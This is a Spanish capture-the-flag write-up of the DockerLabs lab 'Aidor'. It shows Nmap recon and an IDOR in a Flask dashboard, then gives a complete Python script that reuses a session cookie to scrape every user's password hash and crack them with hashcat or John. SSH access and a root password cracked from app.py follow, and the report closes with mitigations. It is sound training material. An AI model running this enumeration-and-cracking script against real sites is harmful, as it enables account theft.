# Reporte de Práctica — Aidor

**Plataforma:** DockerLabs
**Dificultad:** Fácil
**Autor del laboratorio:** El Pingüino de Mario
**Categoría:** IDOR (Insecure Direct Object Reference) y crackeo de hashes
**Herramientas utilizadas:** Nmap, Navegador web (DevTools), Python 3, John the Ripper, SSH

---

## 1. Objetivo

Para esta práctica se utiliza el laboratorio **Aidor**, cuyo nombre ya adelanta la vulnerabilidad principal: **IDOR (Insecure Direct Object Reference)**. El objetivo es identificar que el panel de usuario expone un identificador numérico manipulable en la URL, automatizar la extracción masiva de los hashes de contraseña de todos los usuarios registrados, crackearlos, acceder por **SSH** con una de las cuentas obtenidas y finalmente escalar privilegios hasta conseguir acceso como **root**.

![Ficha del laboratorio Aidor](../images/Aidor/01-tarjeta-maquina-aidor.png)

*Figura 1. Ficha de la práctica "Aidor" en la plataforma, clasificada con dificultad **Fácil** y publicada por El Pingüino de Mario.*

---

## 2. Despliegue del laboratorio

Se despliega la máquina vulnerable mediante el script de despliegue automático:

```bash
sudo bash auto_deploy.sh aidor.tar
```

![Despliegue del contenedor Aidor](../images/Aidor/02-despliegue-maquina-dockerlabs.png)

*Figura 2. Despliegue del contenedor Docker del laboratorio Aidor. La herramienta asigna la dirección **172.17.0.2** como IP de la máquina objetivo.*

---

## 3. Reconocimiento (Escaneo de puertos y servicios)

Se realiza un escaneo completo de puertos con Nmap:

```bash
sudo nmap -p- -sS -sC -sV --min-rate 5000 -n -vvv -Pn 172.17.0.2
```

Este comando ejecuta un escaneo **agresivo y exhaustivo de puertos y servicios** con Nmap contra el host `172.17.0.2` (una IP típica de la red *bridge* por defecto de Docker), usando privilegios de administrador para enviar paquetes crudos.

**Desglose parte por parte**

| Parte | Función | Detalle operativo |
|---|---|---|
| `sudo` | Privilegios elevados | Necesario en Linux para abrir *raw sockets* (sockets crudos) y forjar paquetes TCP SYN. |
| `nmap` | Binario principal | Escáner de red y auditoría de puertos. |
| `-p-` | Todos los puertos TCP | Escanea del 1 al 65535 (en lugar de solo los 1000 más comunes). |
| `-sS` | *TCP SYN scan* (*stealth*) | Envía SYN; si recibe SYN/ACK, marca el puerto como abierto y envía RST sin completar el *handshake*. |
| `-sC` | Scripts por defecto | Ejecuta el conjunto equivalente a `--script=default` del motor NSE (detección básica, banners, checks comunes). |
| `-sV` | Detección de versión | Sondea puertos abiertos para identificar servicio, software y versión. |
| `--min-rate 5000` | Ritmo mínimo de envío | Intenta enviar al menos **5000 paquetes por segundo**; acelera mucho, pero puede saturar enlaces o disparar alertas. |
| `-n` | Sin resolución DNS | Evita consultas inversas DNS sobre las IPs; reduce latencia y ruido de red. |
| `-vvv` | Verbosidad máxima | Muestra puertos abiertos al instante, progreso, tiempos y detalles internos mientras corre. |
| `-Pn` | Omitir descubrimiento de host | Asume que el objetivo está activo sin enviar pings/ARP previos (útil si ICMP está bloqueado). |
| `172.17.0.2` | Objetivo | Dirección IPv4 del host o contenedor a escanear. |

![Inicio del escaneo Nmap](../images/Aidor/03-escaneo-nmap-inicio.png)

*Figura 3. Lanzamiento del escaneo contra **172.17.0.2**, con el descubrimiento de host desactivado (`-Pn`).*

![Resultado del escaneo Nmap](../images/Aidor/04-resultado-nmap-puertos.png)

*Figura 4. Resultado del escaneo: el puerto **22/tcp** expone **OpenSSH 10.0p2** sobre Debian y el puerto **5000/tcp** expone un servidor **Werkzeug 3.1.3 (Python 3.13.5)** — el servidor de desarrollo de **Flask** — con el título HTTP **"Iniciar Sesión"**.*

Se confirma que, además del servicio SSH, la máquina expone una aplicación web Flask en el puerto **5000**, que concentrará el resto del análisis.

---

## 4. Reconocimiento de la aplicación web

Al visitar `http://172.17.0.2:5000/` se presenta un formulario de inicio de sesión de un **Dashboard**. Se crea una cuenta nueva con las credenciales **Salva / salva**:

![Página de inicio de sesión del Dashboard](../images/Aidor/05-pagina-login-dashboard.png)

*Figura 5. Formulario de inicio de sesión de la aplicación "Dashboard".*

Al entrar, se presenta un panel con información de perfil bastante normal, pero llama la atención que la URL incluye un parámetro numérico: `http://172.17.0.2:5000/dashboard?id=55`.

![Panel del usuario Salva con id=55](../images/Aidor/06-dashboard-usuario-salva-id55.png)

*Figura 6. Panel de "Salva", cuyo **ID de usuario es 55**, visible tanto en la URL como en la sección "Información del Perfil".*

---

## 5. Identificación de la vulnerabilidad (IDOR)

Para comprobar si ese identificador numérico representa una referencia directa a un objeto (en este caso, a un usuario) sin control de acceso, se registra una segunda cuenta con las credenciales **Miguel / miguel**:

![Panel del usuario Miguel con id=56](../images/Aidor/07-dashboard-usuario-miguel-id56.png)

*Figura 7. El nuevo usuario "Miguel" recibe automáticamente el **ID 56**, un número consecutivo al de "Salva" (55), confirmando que los IDs se asignan de forma secuencial.*

Esto confirma la existencia de la vulnerabilidad: el parámetro `id` de la URL identifica directamente a un usuario en el backend. Mientras la sesión propia permanezca activa, basta con **cambiar manualmente ese número** para visualizar la información de perfil de cualquier otro usuario, sin ningún tipo de validación de que el `id` solicitado pertenezca a la cuenta autenticada.

Se prueba manualmente con otros valores de `id`:

![Panel visualizado con id=54 (usuario aidor)](../images/Aidor/08-dashboard-usuario-aidor-id54.png)

*Figura 8. Al cambiar el parámetro a **`id=54`**, se visualiza el perfil completo del usuario **`aidor`** (correo `aidor@aidor.es`), sin que la aplicación verifique que ese perfil pertenece a la sesión actual.*

![Panel visualizado con id=48 (usuario jordi.pascual)](../images/Aidor/09-dashboard-usuario-jordipascual-id48.png)

*Figura 9. De igual forma, con **`id=48`** se accede al perfil de **`jordi.pascual`**, demostrando que es posible enumerar y visualizar cualquier cuenta del sistema.*

Resulta habitual que la primera cuenta registrada en un sistema (ID `0` o `1`) tenga privilegios de administrador, pero al probar esos valores no se obtiene ningún resultado. Dado que recorrer manualmente, uno por uno, un rango amplio de IDs sería muy poco eficiente, se opta por automatizar la extracción.

---

## 6. Automatización de la extracción masiva de hashes

### 6.1 Obtención de la cookie de sesión

Para poder replicar la sesión autenticada desde un script, se obtiene el valor de la cookie `session` desde las herramientas de desarrollador del navegador:

![Cookies de sesión en las herramientas de desarrollador](../images/Aidor/12-cookies-sesion-devtools.png)

*Figura 10. Valor de la cookie **`session`** capturado desde el navegador, necesario para autenticar las peticiones del script contra el *endpoint* `/dashboard`.*

### 6.2 Construcción del script de explotación

Con ayuda de un asistente de IA, se construye un script en Python que automatiza la enumeración de IDs, reutilizando la cookie de sesión para autenticarse en cada petición:

```bash
nano aidor.py
```

![Creación del script aidor.py](../images/Aidor/10-nano-creacion-script-aidor-py.png)

*Figura 11. Apertura de Nano para crear el script `aidor.py`.*

```python
import requests
from bs4 import BeautifulSoup
import subprocess
import sys
import re

# --- CONFIGURACIÓN ---
BASE_URL = "http://172.17.0.2:5000/dashboard"
SESSION_COOKIE = "eyJ1c2VyX2lkIjo1NH0.azQHnQ.E5PKsNpal9cMgdBjfEQuCEZ-sEs"
OUTPUT_FILE = "hashes.txt"
MAPA_FILE = "mapa.txt"
RESULT_FILE = "resultados_finales.txt"
POTFILE = "hashcat.potfile"
WORDLIST = "/usr/share/wordlists/rockyou.txt"
HASHCAT_MODE = "1400"       # SHA-256
JOHN_FORMAT = "raw-sha256"
ID_RANGE = range(3, 55)     # IDs 3..54

SHA256_RE = re.compile(r"^[a-fA-F0-9]{64}$")

def build_session(cookie_value):
    s = requests.Session()
    s.cookies.set("session", cookie_value)
    return s

def fetch_hash(session, user_id):
    try:
        r = session.get(BASE_URL, params={"id": user_id}, timeout=5)
    except requests.RequestException as e:
        return -1, None, str(e)
    if r.status_code != 200:
        return r.status_code, None, None
    soup = BeautifulSoup(r.text, "html.parser")
    div = soup.find("div", class_="password-hash")
    if not div:
        return r.status_code, None, "div no encontrado"
    return r.status_code, div.get_text(strip=True), None

def extract():
    session = build_session(SESSION_COOKIE)
    results = []
    skipped = []
    print("[*] Iniciando extracción de hashes (IDOR) ...")
    for uid in ID_RANGE:
        status, h, err = fetch_hash(session, uid)
        if err or status != 200 or not h:
            print(f"[-] ID {uid}: {err or status}")
            continue
        h_clean = h.strip()
        if SHA256_RE.match(h_clean):
            results.append((uid, h_clean))
            print(f"[+] ID {uid}: {h_clean[:15]}... (SHA-256)")
        else:
            skipped.append((uid, h_clean))
            print(f"[!] ID {uid}: {h_clean[:15]}... (OMITIDO - no es SHA-256, len={len(h_clean)})")

    # Guardar solo SHA-256 válidos para hashcat/john
    with open(OUTPUT_FILE, "w", encoding="utf-8") as f:
        for uid, h in results:
            f.write(h + "\n")

    # Guardar TODOS los IDs en mapa.txt (incluyendo los omitidos por si acaso)
    with open(MAPA_FILE, "w", encoding="utf-8") as m:
        for uid, h in results + skipped:
            m.write(f"user_{uid}:{h}\n")

    print(f"[*] {len(results)} hashes SHA-256 guardados en {OUTPUT_FILE} ({len(skipped)} omitidos)")
    return len(results) > 0

def crack_with_hashcat():
    cmd = [
        "hashcat", "-m", HASHCAT_MODE,
        "-a", "0",
        OUTPUT_FILE, WORDLIST,
        "--potfile-path", POTFILE,
        "--force",
        "--quiet"
    ]
    print("[*] Lanzando hashcat (-m 1400 SHA-256)...")
    subprocess.run(cmd, check=False)
    print("[*] Crackeo con hashcat finalizado.")

def crack_with_john():
    cmd = [
        "john", f"--format={JOHN_FORMAT}",
        f"--wordlist={WORDLIST}",
        OUTPUT_FILE
    ]
    print("[*] Lanzando john (raw-sha256)...")
    subprocess.run(cmd, check=False)
    print("[*] Crackeo con john finalizado.")

def build_cracked_dict(tool):
    cracked = {}
    if tool == "hashcat":
        # Importante: pasar el mismo --potfile-path y NO usar --quiet aquí
        out = subprocess.run(
            ["hashcat", "-m", HASHCAT_MODE, "--show", "--potfile-path", POTFILE, OUTPUT_FILE],
            capture_output=True, text=True
        ).stdout
    else:
        out = subprocess.run(
            ["john", "--show", f"--format={JOHN_FORMAT}", OUTPUT_FILE],
            capture_output=True, text=True
        ).stdout

    for line in out.splitlines():
        line = line.strip().replace("\r", "")
        if not line or ":" not in line:
            continue
        parts = line.split(":")
        if len(parts) >= 2:
            h = parts[-2].strip().lower()
            pwd = parts[-1].strip()
            cracked[h] = pwd
    return cracked

def resolve_users(tool):
    cracked = build_cracked_dict(tool)
    total = 0
    with open(MAPA_FILE, encoding="utf-8") as m, \
         open(RESULT_FILE, "w", encoding="utf-8") as out:
        for line in m:
            line = line.strip().replace("\r", "")
            if ":" not in line:
                continue
            user, h = line.split(":", 1)
            h_norm = h.strip().lower()
            pwd = cracked.get(h_norm)
            if pwd:
                out.write(f"{user}:{h_norm}:{pwd}\n")
                total += 1
    print(f"[*] {total} contraseñas resueltas con usuario -> {RESULT_FILE}")

if __name__ == "__main__":
    use_john = "--john" in sys.argv
    if extract():
        if use_john:
            crack_with_john()
            resolve_users("john")
        else:
            crack_with_hashcat()
            resolve_users("hashcat")
```

![Código completo del script aidor.py](../images/Aidor/11-codigo-script-idor-python.png)

*Figura 12. Contenido de `aidor.py`: reutiliza la cookie de sesión capturada para recorrer el rango de IDs `3` a `54`, extrae el hash de cada perfil desde el `div` con clase `password-hash` del HTML de respuesta, y automatiza el posterior crackeo con **hashcat** o **John the Ripper**.*

**Qué hace cada función, en resumen**

| Función | Propósito |
|---|---|
| `build_session()` | Crea una sesión de `requests` que reutiliza la cookie `session` capturada manualmente, evitando tener que iniciar sesión de nuevo por cada petición. |
| `fetch_hash()` | Realiza una petición `GET` a `/dashboard?id=<uid>` y extrae el texto del elemento HTML `<div class="password-hash">` con BeautifulSoup. |
| `extract()` | Recorre el rango de IDs definido (`3` a `54`), separa los hashes válidos en formato SHA-256 de los que no cumplen el patrón, y los guarda en `hashes.txt` y `mapa.txt`. |
| `crack_with_hashcat()` / `crack_with_john()` | Invocan la herramienta de crackeo correspondiente contra el diccionario `rockyou.txt`. |
| `build_cracked_dict()` | Lee la salida de la herramienta de crackeo (`--show`) y arma un diccionario `hash → contraseña`. |
| `resolve_users()` | Cruza `mapa.txt` con el diccionario de contraseñas crackeadas y genera `resultados_finales.txt` con el formato `usuario:hash:contraseña`. |

> **Nota del autor:** en el primer intento se configuró el script asumiendo que el hash era **MD5**, cuando en realidad correspondía a **SHA-256** (64 caracteres hexadecimales). Tras detectar el error se ajustó `HASHCAT_MODE`, `JOHN_FORMAT` y la expresión regular de validación (`SHA256_RE`) al algoritmo correcto.

### 6.3 Ejecución del script y resultados

Se ejecuta el script, recorriendo automáticamente todos los IDs del rango definido:

```bash
python3 aidor.py
```

![Ejecución del script de extracción de hashes](../images/Aidor/13-ejecucion-script-extraccion-hashes.png)

*Figura 13. El script recorre los IDs e identifica, uno por uno, los hashes en formato **SHA-256** de cada perfil de usuario.*

Tras el crackeo automático contra el diccionario `rockyou.txt`, se listan las contraseñas recuperadas:

```bash
cat resultados_finales.txt
```

![Resultados finales de usuarios y contraseñas](../images/Aidor/14-resultados-finales-contrasenas.png)

*Figura 14. La mayoría de las cuentas (IDs 3 a 51) comparten la misma contraseña genérica **`password`**, mientras que tres cuentas destacan con contraseñas propias: **`pingu : pingu`**, **`pepe : pepe`** y **`aidor : chocolate`**.*

Tras probar estas credenciales, se determina que **únicamente la cuenta `aidor` tiene habilitado el acceso por SSH**.

---

## 7. Acceso inicial por SSH

Con las credenciales obtenidas, se inicia sesión directamente por SSH:

```bash
ssh aidor@172.17.0.2
```

![Conexión SSH exitosa con el usuario aidor](../images/Aidor/15-conexion-ssh-aidor.png)

*Figura 15. Inicio de sesión SSH exitoso como `aidor`, con la contraseña `chocolate` obtenida del crackeo.*

---

## 8. Escalada de privilegios

### 8.1 Búsqueda de binarios con permisos SUID

Como primer paso habitual de enumeración, se buscan binarios con el bit **SUID** activado:

```bash
find / -perm -4000 2>/dev/null
```

![Búsqueda de binarios con bit SUID](../images/Aidor/16-busqueda-binarios-suid.png)

*Figura 16. El resultado solo incluye binarios estándar del sistema (`su`, `gpasswd`, `umount`, `chfn`, `chsh`, `mount`, `newgrp`, `passwd`), ninguno de ellos explotable para escalar privilegios en esta configuración.*

### 8.2 Búsqueda de archivos interesantes

Al no encontrar binarios SUID aprovechables, se amplía la búsqueda hacia archivos de código, notas o configuraciones que pudieran contener información sensible:

```bash
find / -type f \( -name "*.py" -o -name "*.txt" -o -name "*.sh" \) 2>/dev/null
```

Este comando busca, en todo el sistema de archivos, archivos regulares cuya extensión sea `.py`, `.txt` o `.sh` (scripts de Python, archivos de texto o scripts de shell), descartando los errores de permisos.

![Búsqueda de archivos de interés](../images/Aidor/17-busqueda-archivos-interesantes.png)

*Figura 17. Entre los resultados destaca el archivo **`/home/app.py`**, el código fuente de la propia aplicación web.*

### 8.3 Identificación del hash de la cuenta root

Al inspeccionar `app.py`, se localiza el bloque de inicialización de la base de datos, donde se inserta un usuario de ejemplo:

![Fragmento de app.py con el hash de root](../images/Aidor/18-contenido-app-py-hash-root.png)

*Figura 18. El código inserta un usuario **`root`** con el hash **`aa87ddc5b4c24406d26ddad771ef44b0`**, acompañado de un comentario que indica (incorrectamente) que se trata de un hash SHA-256.*

Aunque el comentario del propio código afirma que la contraseña está hasheada en **SHA-256**, el valor tiene exactamente **32 caracteres hexadecimales**, la longitud característica de un hash **MD5**, no de SHA-256 (64 caracteres). Se procede entonces a crackearlo como MD5.

Se guarda el hash en un archivo:

```bash
echo "aa87ddc5b4c24406d26ddad771ef44b0" > hash_md5.txt
```

Este comando crea (o sobrescribe) un archivo de texto llamado `hash_md5.txt` en el directorio actual y guarda dentro el hash MD5 especificado, preparándolo para pasárselo a herramientas como John o Hashcat.

**Desglose parte por parte**

| Parte | Función | Detalle técnico |
|---|---|---|
| `echo` | Imprimir texto | Comando de shell que envía la cadena recibida a la salida estándar (*stdout*), añadiendo un salto de línea al final. |
| `"aa87ddc5b4c24406d26ddad771ef44b0"` | Cadena literal (hash) | El valor del hash MD5 (32 caracteres hexadecimales = 128 bits). Las comillas dobles protegen la cadena para que el shell la trate como un único argumento literal, sin interpretaciones extrañas. |
| `>` | Redirección de salida (sobrescritura) | Redirige *stdout* al archivo indicado en lugar de mostrarlo en pantalla. Si el archivo no existe, lo crea; si ya existe, borra su contenido anterior. |
| `hash_md5.txt` | Archivo de destino | Nombre del fichero creado en el directorio de trabajo actual (`pwd`). |

![Creación del archivo con el hash MD5](../images/Aidor/19-creacion-archivo-hash-md5.png)

*Figura 19. El hash de la cuenta `root` queda guardado en `hash_md5.txt`, listo para el ataque de diccionario.*

### 8.4 Crackeo del hash con John the Ripper

Se ejecuta John the Ripper en modo diccionario contra el hash guardado:

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash_md5.txt
```

Este comando ejecuta **John the Ripper** en modo ataque de diccionario para intentar romper uno o varios hashes **MD5 sin sal** almacenados en `hash_md5.txt`, comparándolos contra las contraseñas de `rockyou.txt`.

**Desglose parte por parte**

| Parte | Función | Detalle técnico |
|---|---|---|
| `john` | Binario principal | Ejecuta **John the Ripper**, herramienta de auditoría y recuperación de contraseñas *offline*. |
| `--format=raw-md5` | Tipo de hash | Indica explícitamente que el archivo contiene hashes **MD5 puros** (32 caracteres hexadecimales, sin sal ni formato `user:hash` complejo). Evita que John los confunda con otros algoritmos de longitud similar (como NTLM o MD4). |
| `--wordlist=/usr/share/wordlists/rockyou.txt` | Diccionario | Activa el modo diccionario (*wordlist mode*) usando `rockyou.txt`, una lista estándar en Kali Linux con ~14 millones de contraseñas reales filtradas. |
| `hash_md5.txt` | Archivo objetivo | Fichero de texto plano que contiene el hash (o lista de hashes, uno por línea) a crackear. |

![Crackeo del hash MD5 con John the Ripper](../images/Aidor/20-john-crackeo-hash-md5.png)

*Figura 20. John the Ripper recupera la contraseña en texto plano: **`estrella`**.*

### 8.5 Escalada de privilegios a root

Con la contraseña obtenida, se cambia de usuario a **root**:

```bash
su root
```

![Escalada de privilegios a root](../images/Aidor/21-escalada-privilegios-root.png)

*Figura 21. Tras ingresar la contraseña `estrella`, `whoami` confirma acceso como **root**, completando la escalada de privilegios sobre la máquina.*

---

## 9. Resultado

Se logró comprometer por completo la máquina objetivo siguiendo la siguiente cadena de ataque:

1. **Reconocimiento** con Nmap → SSH (22) y aplicación Flask/Werkzeug (5000).
2. **Identificación de IDOR**: el parámetro `id` en `/dashboard?id=<n>` referencia directamente a un usuario, sin validar que pertenezca a la sesión autenticada.
3. **Confirmación manual** registrando dos cuentas (`Salva` → id 55, `Miguel` → id 56) y visitando otros IDs (54, 48) para ver perfiles ajenos.
4. **Automatización con Python**: un script reutiliza la cookie de sesión para recorrer los IDs del 3 al 54, extrayendo el hash de contraseña de cada perfil.
5. **Crackeo masivo** contra `rockyou.txt`, obteniendo contraseñas para la mayoría de las cuentas, destacando `pingu`, `pepe` y `aidor` (`chocolate`) con contraseñas propias.
6. **Acceso SSH** con la única cuenta habilitada para ello (`aidor`).
7. **Enumeración de post-explotación**: sin binarios SUID aprovechables, se amplía la búsqueda a archivos de código y texto, encontrando `/home/app.py`.
8. **Identificación de un hash MD5** (mal documentado como SHA-256 en un comentario del código) perteneciente a la cuenta `root`.
9. **Crackeo del hash con John the Ripper**, obteniendo la contraseña `estrella`.
10. **Escalada de privilegios a root** mediante `su root`.

## 10. Conclusión

Esta práctica ilustra de forma muy clara el riesgo de los **IDOR**: un simple parámetro numérico y secuencial en la URL, sin ningún control de autorización a nivel de objeto, permite enumerar y extraer información sensible (en este caso, hashes de contraseña) de **todos los usuarios del sistema**, incluso de forma completamente automatizada. A esto se suma un error de documentación en el propio código fuente (`app.py`), que identificó erróneamente un hash MD5 como SHA-256, exponiendo finalmente la contraseña de la cuenta `root`. Como medidas de mitigación se recomienda:

- Implementar **controles de autorización a nivel de objeto** en el servidor: verificar siempre que el `id` solicitado corresponda al usuario autenticado en la sesión, en lugar de confiar en el valor recibido desde el cliente.
- Utilizar **identificadores no secuenciales e impredecibles** (como UUIDs) en lugar de IDs numéricos consecutivos, dificultando la enumeración masiva.
- **No exponer hashes de contraseña** (ni siquiera parcialmente) en el HTML renderizado al cliente; esta información nunca debería viajar hacia el navegador.
- Aplicar **hashing robusto y con sal** (bcrypt, scrypt o Argon2) en lugar de algoritmos rápidos y sin sal como MD5 o SHA-256 puro, que son triviales de crackear con diccionarios como `rockyou.txt`.
- **No reutilizar la misma contraseña genérica** para múltiples cuentas de prueba o de sistema, ya que una sola contraseña filtrada compromete a todas las cuentas que la comparten.
- Implementar **limitación de tasa (rate limiting)** y monitoreo sobre *endpoints* que devuelven datos de usuario, para detectar patrones de enumeración automatizada como el usado en esta práctica.
- Revisar y mantener actualizada la **documentación interna del código** (comentarios), evitando discrepancias como la observada entre el algoritmo documentado (SHA-256) y el realmente utilizado (MD5), que pueden llevar a decisiones de seguridad erróneas.

---

*Reporte elaborado como parte de la práctica "Aidor" (Fácil).*
